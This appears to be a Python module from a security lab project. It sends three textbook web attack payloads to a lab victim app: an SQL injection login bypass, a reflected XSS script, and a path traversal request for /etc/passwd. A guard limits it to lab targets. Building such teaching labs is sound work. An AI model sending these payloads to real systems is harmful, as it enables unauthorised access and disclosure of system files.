# attacker/modules/web.py - M2.4: web attack payloads -> WEB_ATTACK. Lab-only (targets victim app M2.3).

import sys

import requests

from attacker.modules.recon import load_lab, guard

# one payload per vuln class exposed by victim/webapp.py (M2.3)
PAYLOADS = [
    ("POST", "/login",  {"user": "admin", "password": "' OR '1'='1"}),   # SQLi
    ("GET",  "/search", {"q": "<script>alert(1)</script>"}),             # reflected XSS
    ("GET",  "/file",   {"name": "../../../../etc/passwd"}),             # path traversal
]
def run(target, port, payloads=PAYLOADS):
    """Send each payload; return [(path, status_code | 'err:...')]. Never raises on network error."""
    base = f"http://{target}:{port}"
    out = []
    for method, path, data in payloads:
        try:
            r = requests.request(
                method, base + path,
                params=data if method== "GET" else None,
                data=data if method=="POST" else None,
                timeout=3,
            )
            out.append((path, r.status_code))
        except requests.RequestException as e:
            out.append((path, f"err:{e.__class__.__name__}"))
    return out

if __name__ == "__main__":
    lab = load_lab()
    target = guard(sys.argv[1] if len(sys.argv) > 1 else lab["lab"]["pi_ip"], lab)
    for path, status in run(target, lab["ports"]["web_app"]):
        print(f"{path} -> {status}")
    